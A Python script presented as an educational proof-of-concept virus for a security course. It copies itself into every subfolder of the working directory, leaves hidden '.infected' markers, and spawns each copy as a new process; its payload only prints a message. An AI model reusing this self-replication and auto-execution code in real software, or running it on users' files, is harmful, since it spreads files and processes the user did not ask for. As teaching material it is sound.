"""
========================================================
  EDUCATIONAL PROOF-OF-CONCEPT VIRUS
  Created for: Systems Security Course Project
  Purpose: Demonstrate virus replication behavior
  Harmful actions: NONE
========================================================
  HOW IT WORKS (Virus behaviors demonstrated):
  1. REPLICATION  - Copies itself into every subfolder
                    found inside a target directory
  2. EXECUTION    - Each copy runs automatically
  3. PAYLOAD      - Harmless "You've been virused!" prompt
  4. PERSISTENCE  - Leaves an infection marker so it
                    doesn't re-infect the same folder
========================================================
"""

import os
import sys
import shutil
import platform
import subprocess
import time

# ─────────────────────────────────────────────
#  CONFIGURATION
# ─────────────────────────────────────────────
VIRUS_NAME      = "edu_virus.py"          # This script's own name
MARKER_FILE     = ".infected"             # Hidden marker left in infected folders
PAYLOAD_MESSAGE = """
╔══════════════════════════════════════════╗
║                                          ║
║       ⚠️  YOU HAVE BEEN VIRUSED! ⚠️       ║
║                                          ║
║   This is a harmless educational virus   ║
║   created for a Systems Security course. ║
║                                          ║
║   Virus behaviors demonstrated:          ║
║    • Self-replication across folders     ║
║    • Automatic execution of each copy   ║
║    • Infection marker to track spread    ║
║                                          ║
║        No files were harmed. 😊          ║
║                                          ║
╚══════════════════════════════════════════╝
"""

# ─────────────────────────────────────────────
#  STEP 1 — PAYLOAD
#  Show the harmless virus message
# ─────────────────────────────────────────────
def trigger_payload():
    print(PAYLOAD_MESSAGE)
    time.sleep(1)


# ─────────────────────────────────────────────
#  STEP 2 — REPLICATION
#  Copy itself into every subfolder of target
# ─────────────────────────────────────────────
def replicate(target_dir):
    current_file = os.path.abspath(__file__)
    infected     = []
    skipped      = []
    failed       = []

    print(f"[~] Scanning: {target_dir}\n")

    try:
        subfolders = [
            os.path.join(target_dir, entry)
            for entry in os.listdir(target_dir)
            if os.path.isdir(os.path.join(target_dir, entry))
        ]
    except PermissionError:
        print(f"[✗] Permission denied to scan '{target_dir}'")
        return

    if not subfolders:
        print("[!] No subfolders found in the target directory.")
        return

    for folder in subfolders:
        marker = os.path.join(folder, MARKER_FILE)

        # Skip already infected folders (persistence check)
        
        if os.path.exists(marker) and not os.path.exists(os.path.join(folder, VIRUS_NAME)):
            # If marker exists but virus file doesn't, it means the folder was partially infected
            pass
        
        elif os.path.exists(marker):
            skipped.append(folder)
            print(f"[~] Already infected, skipping : {folder}")
            continue
        

        dest = os.path.join(folder, VIRUS_NAME)
        try:
            # Copy itself
            shutil.copy2(current_file, dest)

            # Leave infection marker
            with open(marker, "w") as f:
                f.write(f"Infected by {VIRUS_NAME} (educational demo)\n")

            infected.append(folder)
            print(f"[✓] Replicated to : {folder}")

            # Execute the copy
            execute_copy(dest)

        except PermissionError:
            failed.append(folder)
            print(f"[✗] Permission denied : {folder}")
        except Exception as e:
            failed.append(folder)
            print(f"[✗] Failed ({folder}): {e}")
            

    # ── Summary ──
    print("\n" + "═" * 45)
    print(f"  Replication complete!")
    print(f"  ✓ Infected : {len(infected)} folder(s)")
    print(f"  ~ Skipped  : {len(skipped)} already infected")
    print(f"  ✗ Failed   : {len(failed)} folder(s)")
    print("═" * 45)


# ─────────────────────────────────────────────
#  STEP 3 — EXECUTION
#  Run the copied script from the new location
# ─────────────────────────────────────────────
def execute_copy(script_path):
    """Launch the replicated copy as a separate process."""
    try:
        if platform.system() == "Windows":
            subprocess.Popen(
                ["python", script_path, "--replicated"],
                creationflags=subprocess.CREATE_NEW_CONSOLE
            )
        else:
            subprocess.Popen(
                ["python3", script_path, "--replicated"],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
        print(f"  [▶] Executed copy at : {script_path}")
    except Exception as e:
        print(f"  [✗] Could not execute copy: {e}")


# ─────────────────────────────────────────────
#  MAIN ENTRY POINT
# ─────────────────────────────────────────────
def main():
    os_name = platform.system()
    is_copy = "--replicated" in sys.argv   # Was this launched as a replicated copy?

    print("═" * 45)
    print("  EDU-VIRUS — Systems Security Demo")
    print(f"  Running on   : {os_name}")
    print(f"  Script path  : {os.path.abspath(__file__)}")
    print(f"  Mode         : {'Replicated copy' if is_copy else 'Original'}")
    print("═" * 45)

    # Always trigger the payload (harmless message)
    trigger_payload()

    if is_copy:
        # Replicated copies just show the message and stop
        # (no infinite chain replication)
        print("[i] This is a replicated copy. Replication stops here.\n")
        input("    Press Enter to close...")
        return

    # ── Original script: ask for target directory ──
    print("\n[?] Enter the target directory to spread into.")
    print("    All subfolders inside it will be infected.\n")
    
    # Default to current directory for ease of testing, but can be changed to user input at line 92 if desired or line 177
    target = os.path.abspath(os.getcwd())  
    while True:
       # target = input("Target directory > ").strip()
        if os.path.isdir(target):
            break
        print(f"  [ERROR] '{target}' is not a valid directory. Try again.\n")

    print()
    replicate(target)


if __name__ == "__main__":
    main()
